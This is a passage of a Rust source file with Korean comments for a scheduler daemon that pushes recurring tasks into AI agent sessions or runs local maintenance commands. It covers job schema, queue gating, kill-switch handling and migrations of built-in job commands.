//! Heartbeat 스케줄러 — 24/365 상주 데몬이 정해진 시각에 반복 업무를 발화한다.
//! cron과의 차이: 살아있는 AI 세션의 stdin에 자연어 과업을 push하고,
//! 대상 역할이 부재하면 launch-agent로 깨워서 주입한다.

use crate::state::{now_epoch, state_dir, Daemon, HideConsole};
use chrono::{Datelike, Local, NaiveTime, TimeZone};
use serde::{Deserialize, Serialize};
use serde_json::json;
use std::collections::HashMap;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

const TICK_SECS: u64 = 30;
/// ★(0.14.31 · WP-3 B) `via_queue` 잡의 enqueue 경로 태그(`QueueEntry::origin`) — 관통 추적용.
/// alert 라우팅의 `"alert"` 와 **다른 값**이다: 같은 큐에 들어가도 출처가 다르다(스케줄 발화 ↔
/// 데몬 경보). 배달 규칙은 origin 을 보지 않으므로 동작 차이는 없고 관측만 갈린다.
const SCHEDULE_QUEUE_ORIGIN: &str = "schedule";
/// ★(0.14.31 · 리뷰 R1 · codex blocking) 큐 경유가 **계약**인 push 의 action 이름.
/// 구 데몬(`fire()` 의 match 가 push·command 뿐)은 이 action 을 `unknown action` 으로 거절한다 —
/// 즉 데몬을 되돌려도 이 잡은 **주입되지 않는다**(게이트 없이 발화하느니 발화하지 않는 쪽).
pub(crate) const ACTION_PUSH_QUEUED: &str = "push_queued";
/// 구 데몬(v0.14.30 · 이 브랜치 이전)이 아는 action 전부 — 강등 안전성 핀의 대조군.
#[cfg(test)]
pub(crate) const LEGACY_ACTIONS: &[&str] = &["push", "command"];
/// `via_queue` 적재의 활성 큐 상한 — 기존 enqueue 3경로와 **같은 100**(경보와 달리 보호선을
/// 따로 두지 않는다: 시간당 1회 발화라 적체 축이 아니다).
const SCHEDULE_QUEUE_CAP: usize = 100;
/// ★(0.14.42 · 설계 H2) 직접 push 의 **하드축 우회 적재** 보호선(전체 깊이) — CSO 경보 보호선
/// ([`crate::alert_route::CSO_QUEUE_HEADROOM`] = 50)과 같은 선례다. 활성 큐 상한(100)의 나머지 50칸은 CLI
/// `send --queued`·`send-key --queued` 몫이다(부트 각성문 `javis_boot_node` --queued 4회 · javis_wakeup drain ·
/// report_gate · inject_text 타이핑 폴백 — 이 신호들이 우회 적재에 밀려 queue_full 이 되면 ③ 이다).
/// 넘으면 Err(queue_full) → schedule.error(종전 실패 방향). 노브를 끄면(HEAD) 종전 U8 P1 상한 100 이다.
const SCHEDULE_FALLBACK_HEADROOM: usize = 50;
/// ★(0.14.42 · 설계 H2) 틱의 pause 확인과 push 사이에 kill-switch 가 켜졌다 — via_queue 의 `Frozen` 과 같은 규약(ⓒ).
const SCHEDULE_FROZEN_ERR: &str = "delivery_frozen: kill-switch paused between tick and push";
/// ★(0.14.42 · R3SH-1) 입증 못 한 **기계 모양** 초안(사람 바이트 0) 위에서 같은 주기 잡이 같은 입력 세대로 사람 입력
/// 없이 이 횟수를 넘겨 연속 우회되면, 다음 회차는 종전(pre-H)처럼 직접 주입해 잔여를 병합 제출한다(푸는 주체 없는 무기한
/// 보류 차단 · 유계). 2 = 두 회차까지는 초안을 지키고 세 번째에 푼다(5분 잡이면 10분 · 1분 잡이면 2분).
/// 사람 바이트가 있는 초안(오너가 GUI 로 친 글자)은 이 폴백 대상이 아니다 — R3SH-2(오너 결재 대기)의 가시화만 받는다.
const SCHEDULE_DRAFT_DIVERT_MAX: u32 = 2;
/// 예정 시각보다 이만큼 늦게 발견하면 발화하지 않고 missed 처리 (데몬 다운 후 재시작 등)
const MISS_WINDOW_SECS: i64 = 600;
/// 반복(time) + fresh 조합에서 close_after_secs 미설정 시 적용하는 기본 TTL.
/// 매 발화가 유일 역할의 새 surface를 만드는데 회수 트리거가 없으면 24/365 데몬에서
/// surface·roles 맵·PTY fd가 단조 증가한다(원샷+fresh는 1회뿐이나 반복은 무한 누적).
/// close_after_secs를 명시하면 그 값이 우선 — 기본은 주입 과업이 끝날 여유를 둔 보수적 상한.
const FRESH_RECURRING_DEFAULT_TTL_SECS: u64 = 1800;
/// ★(0.14.31 · triage X9) 큐 경유 잡의 fresh 좌석 회수 **하한**(초). 큐 배달은 배달자 틱이
/// 초안·alt-screen·승인대기·빈 좌석 게이트를 통과시킨 뒤에야 주입하므로, 0초 회수는 "적재하고
/// 즉시 버린다" 와 같다.
const QUEUED_CLOSE_MIN_TTL_SECS: u64 = 60;
/// ★(성찰 A4) **배달 유예의 안내 경계**(초) — *회수 시각이 아니다.*
///
/// 종전 이름은 `QUEUED_CLOSE_MAX_WAIT_SECS` 였고 값이
/// [`FRESH_RECURRING_DEFAULT_TTL_SECS`] 와 **같은 상수**였다. 두 성질이 한 숫자에 묶여 있었다:
/// '누수 방지 주기'(좌석을 언제까지 살려 두는가)와 '배달 유예'(적재된 일감의 처분을 얼마나
/// 기다리는가). 그래서 승인 대기가 31분을 넘기면 활성 큐에 항목이 **남아 있는데도** 좌석이
/// 닫혔고, 그 항목은 `record_active_drain(…, "surface_closed")` + `queue.dropped` 로 폐기됐다 —
/// 잡의 일감은 끝내 실행되지 않는데 그 사실은 이미 `schedule.fired{detail:"queued"}`(성공)로
/// 보고된 뒤다. 이제 이 경계는 **안내 이벤트를 내는 시각**일 뿐이고, 미완료 항목이 있으면
/// 좌석을 닫지 않는다(대기의 실질 상한은 큐 항목 자신의 TTL 이 진다 — 배달·만료 어느 쪽이든
/// 처분이 정해지면 그 즉시 회수된다).
const QUEUED_DELIVERY_GRACE_SECS: u64 = 1800;
/// 유예를 넘긴 뒤 안내를 **되풀이하는** 간격(초) — 매 폴링마다 발행하면 관측이 소음이 된다.
const QUEUED_DEFER_NOTICE_INTERVAL_SECS: u64 = 900;
/// 처분 확인 간격(초).
const QUEUED_CLOSE_POLL_SECS: u64 = 5;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct LaunchSpec {
    pub role: String,
    pub agent: String,
    #[serde(default)]
    pub cwd: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(remote = "Self")]
pub struct Job {
    pub id: String,
    /// "HH:MM" (로컬 시간). 원샷(at)·주기(every_minutes) job은 생략.
    #[serde(default)]
    pub time: Option<String>,
    /// 주기 발화 간격(분). 설정 시 time·at 대신 마지막 발화 후 N분마다 반복 발화한다
    /// (절대지침: master 5분 주기 진행% 보고의 하트비트). 0·미설정은 비활성.
    #[serde(default)]
    pub every_minutes: Option<u64>,
    /// ★S1-SUPERVISOR 19b (RULING-S1-SUPERVISOR-02): with `align`, an `every_minutes` job fires at the first scheduler tick at
    /// or after each wall-clock multiple of its period (epoch seconds - the 10-minute marks are the same in every UTC offset
    /// that is a multiple of 10 minutes) instead of `every_minutes` after its last fire, so its phase never drifts with the
    /// boot time. Default false: every existing job keeps the interval rule.
    #[serde(default)]
    pub align: bool,
    /// T3-10 원샷: 절대 epoch 발화 시각 — 처리(발화/missed) 후 job은 파일에서 제거된다
    #[serde(default)]
    pub at: Option<i64>,
    /// T3-10: fresh surface를 발화 후 N초 뒤 자동 close (원샷+fresh의 surface 누수 차단)
    #[serde(default)]
    pub close_after_secs: Option<u64>,
    /// 비어 있으면 매일. ["mon","tue",...]
    #[serde(default)]
    pub days: Vec<String>,
    /// "push" | "command"
    pub action: String,
    #[serde(default)]
    pub to: Option<String>,
    #[serde(default)]
    pub text: Option<String>,
    /// push 액션 전용: 설정 시 이 셸 명령을 데몬이 실행해 그 stdout을 push 텍스트로 쓴다
    /// (결정론 환원: 진행% 산출 같은 도구 출력을 master 앞에 직접 놓아, master가 산출 주체가
    /// 아니라 전달자가 되게 한다). text와 함께 설정되면 text_command 우선.
    #[serde(default)]
    pub text_command: Option<String>,
    #[serde(default)]
    pub command: Option<String>,
    /// push 대상 역할 부재 시: "launch" | "skip"(기본)
    #[serde(default)]
    pub if_absent: Option<String>,
    /// true면 매 발화마다 새 surface를 기동해 주입 (권한·컨텍스트 상속 차단 — cron 격리)
    #[serde(default)]
    pub fresh: bool,
    /// ★T9(R3-P03-3): true 면 **base 데몬 전용** 잡 — 부서 소켓 데몬에서는 `fire()` 진입부의
    /// 단일 관문이 skip 한다(사유 이벤트 1줄). 배경: `ensure_builtin_jobs` 는 모든 cysd 가
    /// 무조건 호출하고(main.rs) schedule_path 는 CYS_PACK_DIR 을 따르므로 부서 데몬도 자기 팩
    /// schedule.json 에 builtin 을 복제 기록한다 — cys-dept 정상 경로는 seed_schedule 이 비워
    /// 주지만, cys 클라이언트 autostart 등 cys-dept 를 경유하지 않는 재기동에서는 seed 가 다시
    /// 돌지 않아 부서 데몬이 base 전용 잡을 실행한다. 추가-전용 스키마 규약(#[serde(default)])
    /// — 구 파일·구 데몬과 양방향 호환(미지 필드 무시·부재=false).
    #[serde(default)]
    pub base_only: bool,
    /// ★(0.14.31 · WP-3 B) true 면 push 를 **큐 경유**로 보낸다 — `fire_push` 의 직접 `inject`
    /// (§8 "스케줄 push 가 큐를 우회한다"의 그 지점)를 타지 않고 대상 좌석의 `pending_queue` 에
    /// 적재해, 배달자(watchdog 틱)가 초안·alt-screen·승인대기·빈 좌석·pause 게이트를 **전부**
    /// 통과시킨 뒤에야 주입한다. 기본 false = 기존 잡 전원 무회귀(추가-전용 스키마 규약).
    ///
    /// 왜 잡마다 고르게 두는가: 직접 주입은 "지금 이 좌석에 즉시" 라는 의미가 필요한 잡
    /// (phoenix 스냅샷 등)의 계약이고, 큐 경유는 "좌석이 받을 준비가 됐을 때" 라는 의미다.
    /// 한쪽으로 통일하면 다른 쪽 잡의 의미가 조용히 바뀐다.
    #[serde(default)]
    pub via_queue: bool,
    #[serde(default)]
    pub launch: Option<LaunchSpec>,
}

/// ★(0.14.31 · 독립 판정 triage X8) **수용 시점 정규화** — `#[serde(remote = "Self")]` 는
/// 파생 구현을 연관함수로 내려두고, 그 위에 이 검증 계층을 씌우는 serde 의 표준 관용이다.
/// 여기가 "큐 경유가 계약인 잡" 의 단일 정규형(`action = push_queued`)을 세우는 지점이다.
impl<'de> Deserialize<'de> for Job {
    fn deserialize<D>(deserializer: D) -> Result<Self, D::Error>
    where
        D: serde::Deserializer<'de>,
    {
        let mut job = Job::deserialize(deserializer)?;
        job.canonicalize_queue_action();
        Ok(job)
    }
}

impl Serialize for Job {
    fn serialize<S>(&self, serializer: S) -> Result<S::Ok, S::Error>
    where
        S: serde::Serializer,
    {
        Job::serialize(self, serializer)
    }
}

impl Job {
    /// ★(triage X8) 큐 경유가 계약인 push 잡을 **구 데몬이 거절하는 표현**으로 정규화한다.
    ///
    /// 강등 안전의 전제는 "구 데몬이 이 잡을 실행하지 못한다" 이다. 그런데 문서가 **지원한다고
    /// 명시한** opt-in 표현(`action:"push" + via_queue:true`)은 구 데몬이 미지 필드를 무시하고
    /// `"push"` 로 읽어 **직접 주입**한다 — 초안·승인대기·alt-screen·빈 좌석 게이트가 통째로
    /// 사라진다. 두 표현은 같은 뜻이므로 저장·수용의 정규형을 하나로 접는다.
    ///
    /// `action` 이 `push` 인 경우에만 만진다 — `command` 등 **다른 action** 을 큐 표현으로
    /// 바꾸면 그것이 운영자 편집의 무언 소실이다(§B-5 · 같은 부류의 결함 X13).
    fn canonicalize_queue_action(&mut self) {
        if self.via_queue && self.action == "push" {
            self.action = ACTION_PUSH_QUEUED.to_string();
        }
    }

    /// 이 잡의 push 가 **큐를 경유해야 하는가**.
    ///
    /// 두 표현이 같은 뜻이다: ①`action:"push_queued"`(구 데몬이 **거절**하는 강등 안전 표현) ·
    /// ②`via_queue:true`(추가-전용 필드 · 기존 잡의 opt-in). 새 builtin 은 ①을 쓰고 ②를 함께
    /// 세운다 — 운영자가 action 을 손으로 `push` 로 되돌려도 신 데몬에서는 큐 경유가 유지된다.
    pub fn uses_queue(&self) -> bool {
        self.via_queue || self.action == ACTION_PUSH_QUEUED
    }
}

/// schedule_state.json 영속 스키마 버전 — 추가-전용 마이그레이션의 기준점.
const SCHEDULE_STATE_VERSION: u32 = 1;

#[derive(Debug, Default, Serialize, Deserialize)]
struct ScheduleState {
    /// 영속 스키마 버전. 구파일(필드 부재)은 serde default로 0으로 로드된다. 향후 필드 변경 시
    /// 이 버전을 올리고 변환기를 추가하라 — 기존 필드는 삭제·개명하지 말고 옆에 추가(추가-전용).
    #[serde(default)]
    schema_version: u32,
    /// job id → 마지막으로 처리(발화 또는 missed)한 예정 시각 epoch
    last_fired: HashMap<String, i64>,
}

pub fn schedule_path() -> PathBuf {
    cys::pack::pack_dir().join("schedule.json")
}

/// ★B2-1(W3): built-in 잡 정의 버전. 잡 내용이 바뀌면 올린다 — 부트 ensure 가 구버전 항목을 갱신하는 기준.
/// v2: R6 W0-4/W0-5 — cycle 전자동 잡 2종(cycle-autopilot-tick·cycle-verifier-watchdog) 추가.
const BUILTIN_JOBS_VERSION: u64 = 2;

// 허용 목록이 아니라 승인 없음이 확인되면 조용히 건너뛰는 목록이다. 실행 권한을 주지 않는다.
// 시드에서 해당 잡이 빠지는 판에서 지울 수 있다.
const RETIRED_SEED_TEXT_COMMANDS: &[(&str, &str)] = &[
    (
        "fleet-adoption-cost-digest",
        "printf '[heartbeat] 일일 fleet 채택/비용 digest — 결정론 read-only 집계. 수치 불변으로 보고하고 COVERAGE DRIFT 경고가 있으면 javis_preflight.py --fix 하라.\\n'; python3 \"${CYS_PACK_DIR:-$HOME/.cys/pack}/bin/javis_fleet_report.py\" --days 7",
    ),
    (
        "content-channel-health-watch",
        "python3 \"${CYS_PACK_DIR:-$HOME/.cys/pack}/bin/javis_channel_watch.py\" --no-push",
    ),
];

#[cfg(test)]
static TEST_RETIRED_SEED_TEXT_COMMANDS: std::sync::Mutex<Vec<String>> =
    std::sync::Mutex::new(Vec::new());

/// built-in 잡 정의(phoenix 인프라 + learn 학습 루프) — 팩 schedule.json 배달이 아니라 코드가 소유한다
/// (schedule.json 이 user-owned 로 전환돼 팩 강제갱신이 사용자 잡을 보존하므로, built-in 잡 진화는 이 코드가
/// 담당). 각 항목에 `_builtin`/`_builtin_version` 마커를 달아 ensure 가 id 로 upsert·버전 대조한다(Job 의
/// 미지 필드는 serde 가 무시). text_command 는 R-CLI-4 게이트가 이 코드 정의와의 정확 일치로 신뢰한다.
/// ★(통합 2026-09-10 · 성찰 P3·P8) **표적 command 이관표** — `(id, 구 표현, 사유)`.
///
/// 왜 필요한가: `apply_builtin_jobs` 는 같은 id·같은 마커·**같은 `_builtin_version`** 이면
/// **무접촉**이다(중복 생성 0 이 그 계약). 그래서 builtin 의 `command` 문자열만 고치면 그 수정은
/// **기존 설치본에 영원히 닿지 않는다** — P3(편성 심박 `--cwd` 누락 = 에러 4 재발)·P8(승격 틱
/// 좌석 신원 누출 = 10분마다 조용한 exit 7)이 신규 설치에서만 고쳐지고 실제 피해 함대에서는
/// 그대로 남는다. 전역 `BUILTIN_JOBS_VERSION` 범프는 반대편 절벽이다: 그 순간 **모든** builtin 이
/// 코드 정의로 통째 교체돼 운영자 수기 편집이 무언 소실된다(§B-5 금지).
///
/// 그래서 `action` 이관(위 X13 선례)과 **같은 규율**을 쓴다 — 이관 대상은 구 빌드가 심은
/// **정확히 그 바이트열**뿐이고, 한 글자라도 다르면 운영자 편집으로 보고 건드리지 않는다.
/// 실패 방향: 표에 없는 편집은 그대로 남는다(무접촉 = 종전 거동 · 침묵 소실 0).
///
/// ★(성찰 2회 · 3/3) 세 번째 원소 `사유` 는 이관 로그가 **맞은 항목의 결함**만 찍기 위한 것이다 —
/// 종전엔 P3·P8 을 고정 나열해 WP6-5 이관에도 남의 사유가 찍혔다.
///
/// ★(성찰 2회 · 3/3) **dcfc728 의 중간 표현(`… --json || rc=1; done; exit $rc`)은 표에 넣지 않는다.**
/// 그 표현은 어떤 태그에도 없다(`git tag --contains dcfc728` = 공집합 · 최신 태그 v0.14.33 의 조상
/// 아님 · 이후 릴리스 범프 커밋 없음) = 미릴리스 — 설치본이 심은 적이 없는 바이트열은 이관 대상이
/// 아니다(표는 "구 빌드가 실제로 심은 것" 만 담는다). 실패 방향: 그 표현을 손으로 심은 설치본이
/// 있다면 무접촉(운영자 편집으로 취급 · 종전 거동 유지 · 소실 0).
const BUILTIN_COMMAND_MIGRATIONS: &[(&str, &str, &str)] = &[
    // P3: `--cwd` 없이 편성을 재생성하던 심박(구 표현).
    (
        "formation-heartbeat",
        "pk=\"${CYS_PACK_DIR:-$HOME/.cys/pack}\"; [ -x \"$pk/bin/cys-dept\" ] || exit 0; [ -f \"$pk/bin/javis_formation.py\" ] || exit 0; for d in $(\"$pk/bin/cys-dept\" list 2>/dev/null); do s=\"$(\"$pk/bin/cys-dept\" sock \"$d\" 2>/dev/null)\" || continue; [ -n \"$s\" ] || continue; python3 \"$pk/bin/javis_formation.py\" ensure --socket \"$s\" --json || true; done",
        "P3 편성 cwd 누락",
    ),
    // P8: `CYS_ROLE` 하나만 지우던 승격 틱(구 표현) — `CYS_SURFACE_ID` 로 좌석 신원이 샜다.
    (
        "ceo-promote-pending-tick",
        "pk=\"${CYS_PACK_DIR:-$HOME/.cys/pack}\"; [ -x \"$pk/bin/cys-dept\" ] || exit 0; env -u CYS_ROLE \"$pk/bin/cys-dept\" promote-if-pending",
        "P8 좌석 신원 누출",
    ),
    // WP6-5: ensure 비0 exit를 삼키던 심박(현재 builtin의 구 표현, 바이트 일치 이관).
    (
        "formation-heartbeat",
        "pk=\"${CYS_PACK_DIR:-$HOME/.cys/pack}\"; [ -x \"$pk/bin/cys-dept\" ] || exit 0; [ -f \"$pk/bin/javis_formation.py\" ] || exit 0; for d in $(\"$pk/bin/cys-dept\" list 2>/dev/null); do s=\"$(\"$pk/bin/cys-dept\" sock \"$d\" 2>/dev/null)\" || continue; [ -n \"$s\" ] || continue; c=\"$(\"$pk/bin/cys-dept\" cwd \"$d\" 2>/dev/null)\" || c=\"\"; python3 \"$pk/bin/javis_formation.py\" ensure --socket \"$s\" ${c:+--cwd \"$c\"} --json || true; done",
        "WP6-5 ensure 비0 exit 삼킴(부서 실패 불가시)",
    ),
    // ★U10(0.14.41): 부서 편성을 본부 팩 env 로 돌리던 심박(0.14.40 builtin 의 바이트 정확 사본).
    (
        "formation-heartbeat",
        "pk=\"${CYS_PACK_DIR:-$HOME/.cys/pack}\"; [ -x \"$pk/bin/cys-dept\" ] || exit 0; [ -f \"$pk/bin/javis_formation.py\" ] || exit 0; rc=0; for d in $(\"$pk/bin/cys-dept\" list 2>/dev/null); do s=\"$(\"$pk/bin/cys-dept\" sock \"$d\" 2>/dev/null)\" || continue; [ -n \"$s\" ] || continue; c=\"$(\"$pk/bin/cys-dept\" cwd \"$d\" 2>/dev/null)\" || c=\"\"; python3 \"$pk/bin/javis_formation.py\" ensure --socket \"$s\" ${c:+--cwd \"$c\"} --json || { rc=1; echo \"formation-heartbeat: ensure failed dept=$d\" >&2; }; done; exit $rc",
        "U10 부서 편성이 본부 팩으로 돎(부서 좌석에 본부 지침 주입·각성 훅 오탐 누적)",
    ),
];

fn builtin_jobs() -> Vec<serde_json::Value> {
    vec![
        json!({
            "id": "phoenix-snapshot-6h",
            "every_minutes": 360,
            "action": "push",
            "to": "master",
            "if_absent": "skip",
            "text_command": "printf '[heartbeat] phoenix 세대 스냅샷 정기화(6h·P2-4) — 손상 치유 소스 최신화.\\n'; python3 \"${CYS_PACK_DIR:-$HOME/.cys/pack}/bin/javis_state_snapshot.py\" snapshot 2>&1 | tail -3",
            "_builtin": "phoenix",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }),
        json!({
            "id": "phoenix-drill-weekly",
            "every_minutes": 10080,
            "action": "push",
            "to": "master",
            "if_absent": "skip",
            "text_command": "printf '[heartbeat] phoenix 주간 격리 드릴(원자성·중단내성 self-test·라이브 무접촉) — 실전이 첫 테스트인 상태 종료(축E E2).\\n'; python3 \"${CYS_PACK_DIR:-$HOME/.cys/pack}/bin/javis_state_snapshot.py\" self-test 2>&1 | tail -5",
            "_builtin": "phoenix",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }),
        // (learn gaps C12③) RSI 학습 루프 정기 잡 — G1 audit 구동자(일 1회)·G5 fleet digest(주 1회).
        // CYS_ROUND_DIR 핀: 데몬 cwd 의존(_round) 대신 canonical ~/.cys/state/learn 고정
        // (launchd cwd=/ 사고 이력·설계안 §3 G5) — 데몬 learn_state_dir 규약과 동일(env 설정 시 승계).
        json!({
            "id": "learn-ttl-audit",
            "every_minutes": 1440,
            "action": "push",
            "to": "master",
            "if_absent": "skip",
            "text_command": "printf '[heartbeat] RSI 학습 TTL 감사(일 1회·G1) — 만기 tombstone·재검 wakeup·lapse 강등·refs 대조의 결정론 산출이다. hard-fail 항목은 능동 조치하라.\\n'; CYS_ROUND_DIR=\"${CYS_ROUND_DIR:-$HOME/.cys/state}\" JAVIS_ROOT=\"${JAVIS_ROOT:-$HOME/.cys/state}\" python3 \"${CYS_PACK_DIR:-$HOME/.cys/pack}/bin/javis_learn.py\" audit --json",
            "_builtin": "learn",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }),
        json!({
            "id": "fleet-digest",
            "every_minutes": 10080,
            "action": "push",
            "to": "master",
            "if_absent": "skip",
            "text_command": "printf '[heartbeat] 주간 fleet digest(G5) — 채택 학습물·사후 효과(ROI)·게이트 지출의 결정론 read-only 집계다. 수치 불변으로 보고하라. 추천 0건 지속=게이트 비용 재조정 검토 트리거.\\n'; CYS_ROUND_DIR=\"${CYS_ROUND_DIR:-$HOME/.cys/state}\" python3 \"${CYS_PACK_DIR:-$HOME/.cys/pack}/bin/javis_fleet_report.py\" --days 7 2>&1 | tail -40",
            "_builtin": "learn",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }),
        // ── (R6 W0-4) cycle 전자동 틱 — javis_cycle_autopilot.py tick 매분 구동 ──────────
        // ★action="command" 핀(크리틱 B3 ①): 이 잡을 push 로 만들면 매분 master stdin 에
        //   기계 문안이 꽂힌다(폭주 — 라운드1 홍수 결함군 재생산). command 레인(fire_command)
        //   은 stdin 주입 0 이고, R-CLI-4 정확일치 게이트는 text_command(push 레인) 전용이라
        //   command 레인과 충돌하지 않는다 — 선례: pack seed 의 owner-progress-gate-5min
        //   (GUIDE-fullauto-cycle §3 배선안과 동일 레인).
        // ★모드/역할은 STATE_DIR/mode·roles **파일 채널**(javis_cycle_autopilot.mode()/roles()):
        //   command 문자열에 CYS_AUTOPILOT_MODE=live 접두를 심으면, 이 잡은 `_builtin` 마커
        //   잡이라 BUILTIN_JOBS_VERSION 범프 때 apply_builtin_jobs 가 코드 정의로 통째 교체 —
        //   live 가 shadow 로 **무언 회귀**한다(크리틱 B3 ②). 파일 채널은 잡 문자열과 독립이라
        //   버전 범프에 살아남는다.
        // ★shadow 기본이라 이 배선 자체는 무해 — tick 은 would_fire 를 원장에 기록만 하고
        //   아무것도 발화하지 않는다(live 승격은 운영자의 STATE_DIR/mode 파일이 별도 수행).
        //   tick 은 정상 skip 도 exit 0([v2.1 ③] 계약)이라 `; exit 0` 꼬리 불요 — 비0 은
        //   진짜 내부 오류뿐이고 그것만 schedule.error 로 표면화되는 것이 의도다.
        json!({
            "id": "cycle-autopilot-tick",
            "every_minutes": 1,
            "action": "command",
            "command": "CYS_PROJECT_ROOT=\"${CYS_PROJECT_ROOT:-$HOME}\" python3 \"${CYS_PACK_DIR:-$HOME/.cys/pack}/bin/javis_cycle_autopilot.py\" tick",
            "_builtin": "cycle",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }),
        // ── (R6 W0-5) 검증자 워치독 — bootstrap-verifier --ensure 10분 주기 ────────────
        // --ensure 는 멱등(P0-1): 검증자 surface 실재 + heartbeat 신선이면 no-op exit 0 —
        // 건강 상태에서 중복 pane 생성 0. 죽은/부재 워처만 현행 기동 로직으로 재기동한다.
        // action="command" 이유·모드 파일 채널·shadow 무해성은 위 tick 잡 주석과 동일.
        json!({
            "id": "cycle-verifier-watchdog",
            "every_minutes": 10,
            "action": "command",
            "command": "CYS_PROJECT_ROOT=\"${CYS_PROJECT_ROOT:-$HOME}\" python3 \"${CYS_PACK_DIR:-$HOME/.cys/pack}/bin/javis_cycle_autopilot.py\" bootstrap-verifier --ensure",
            "_builtin": "cycle",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }),
        // ── ★T9(P3-1 ⓑ) 상비편성 심박 — 10분 틱으로 전 부서 formation ensure ────────────
        // **신규 id 라 BUILTIN_JOBS_VERSION 범프 불요·금지**(R3-P03-3: 신규 id 는 버전 무관
        // append(:None→push) — 범프하면 기존 builtin 6종이 코드 정의로 통째 교체돼 운영자 수기
        // 편집이 무언 소실된다). 부서 팩 schedule 은 seed_schedule 이 설계상 비우므로 이 틱의
        // 소유는 **base 데몬**이고, base_only+fire() 관문이 부서 데몬 복제 실행을 차단한다.
        // command 레인(스케줄 push 아님 — master stdin 무주입)·`--force-surface` 금지
        // (javis_formation._surface: 주기 잡에 붙이면 매 틱 토스트 스팸). ensure 자체가
        // 소켓키 싱글플라이트+시도 원장(역할당 MAX 3·쿨다운)으로 유계라 10분 틱이 폭주 축이
        // 되지 않는다(P3-1 폭주 앵커 ① 방어). agent 전멸 부서의 유일 자동 복구 경로(치명 ③).
        // ★한계(SF-3·기지): 전 부서를 fire_command 단일 600s 캡 안에서 직렬 순회
        // — _boot_node 역할당 200s 상한이라 편성 폭풍 시 1부서만으로 캡 초과 가능. fire_command
        // 는 kill_on_drop 미설정이라 타임아웃해도 자식은 완주(작업·원장 정상 — 폭주 아님)하고
        // 그 틱에 'command timed out' 오보 1줄만 남는다. 부서당 timeout 래핑은 플랫폼별
        // timeout(1) 가용성이 갈려 보류(coreutils 비보장 — macOS 기본엔 없음).
        // ★한계(R3-WINTICK-5 · 2026-08-26): 이 페이로드는 POSIX 셸 문법(`${VAR:-}`·`$( )`·
        //   `for … do … done`)이라 Windows 에서 `command_shell()` 이 **cmd /C 로 폴백하면
        //   매 틱 실패**한다. 그 폴백 조건은 동봉 `runtime\git\...\bash.exe` 결손 — 즉 P4-2
        //   advisory 가 진단하는 상태와 **같은 근본원인**이고, 파일 하나가 ⓐ훅 전면 무발화
        //   (U-20) ⓑ이 편성 심박(agent 전멸 부서의 유일 자동 복구) ⓒ아래 승격 집행 틱을
        //   동시에 끊는다. 사용자 가시화는 그 advisory 본문이 담당한다(lib.rs
        //   `windows_runtime_damage_notice` — 회귀 핀 `windows_runtime_damage_notice_contract`
        //   가 파급 고지 문언을 단언). 여기 관측은 schedule.warning/error 버스 이벤트뿐이다.
        json!({
            "id": "formation-heartbeat",
            "every_minutes": 10,
            "action": "command",
            "base_only": true,
            // 실패 방향: 부서별 실패를 누적해 표면화하되 나머지 부서·다음 주기 복구는 계속한다.
            // ★(성찰 2회 · 3/3) 실패 **부서를 지목**한다 — `fire_command` 는 stderr 꼬리 200자만 남기므로
            //   `rc=1` 만으로는 어느 부서가 실패했는지 알 수 없었다. 실패 분기에서 stderr 로
            //   `formation-heartbeat: ensure failed dept=<부서>` 1줄을 낸다(팩의 예외 메시지 뒤에 붙어
            //   꼬리 200자 안에 부서명이 남는다). 실패 방향: 여러 부서가 실패하면 꼬리에는 마지막
            //   부서만 남을 수 있다(앞선 부서는 잘림) — 0 이 아니라 ≥1 을 지목한다.
            // ★exit 1 도달 범위(정직 · 팩 `_cmd_ensure` 의 `return 1 if state_kind(state) == "failed" else 0` 과 정합): `javis_formation.py ensure`
            //   는 `state_kind(state) == "failed"` 일 때만 1 을 돌리는데, `classify()`·`ensure()` 의
            //   반환 집합은 complete / partial:* / pending-cli:* / pending-resource 뿐이라 `failed` 에 닿는
            //   길은 **최후 catch-all(`except Exception` → state="failed:<예외명>")** 하나고, 그 밖의 비0
            //   은 **인터프리터 사고**(python3 부재·구문 오류·SystemExit·시그널)다. held(시도 원장 보류)·
            //   pending-*·partial:*(booting·inflight·paused·gate-unknown) 은 전부 **0** 이라 rc 로는 보이지
            //   않는다(상태파일 held/gate 키가 흔적). 즉 이 잡의 exit 1 = "예외로 편성이 failed 로 확정"
            //   또는 "파이썬이 못 돌았다" 이며, 평시 심박 소음이 아니다.
            // ★U10(0.14.41 · 반박 M1/DD1): 부서마다 **그 부서 팩**으로 편성을 돌린다(`lp` · cys-dept `dept_pack` 과
            //   같은 규칙 `$HOME/.cys/pack-dept-<d>`). 종전엔 본부 데몬 env 의 팩으로 돌아, 죽은 부서 좌석을 되살릴
            //   때마다 본부 지침·MEMORY 를 부서 좌석에 주입하고 각성 훅 경고를 오탐으로 쌓았다. 부서 팩이 설치
            //   전(boot_node 부재)이면 `$pk`(종전 값)로 접는다 — 편성이 'boot_node 부재' 실패로 번지지 않는다(③).
            //   본부 팩에 kill-switch 파일(AUTOPILOT_PAUSED)이 있어도 `$pk` 로 접는다 — 종전엔 그 파일이 부서 편성도
            //   멈췄다(javis_formation paused_paths = `$PACK_DIR/AUTOPILOT_PAUSED`) · 팩 전환이 정지를 우회하지 않는다.
            //   CYS_STATE_DIR 무접촉(편성 싱글플라이트 락 불변식). 기존 설치본은 아래 이관표(U10 항목)로 닿는다.
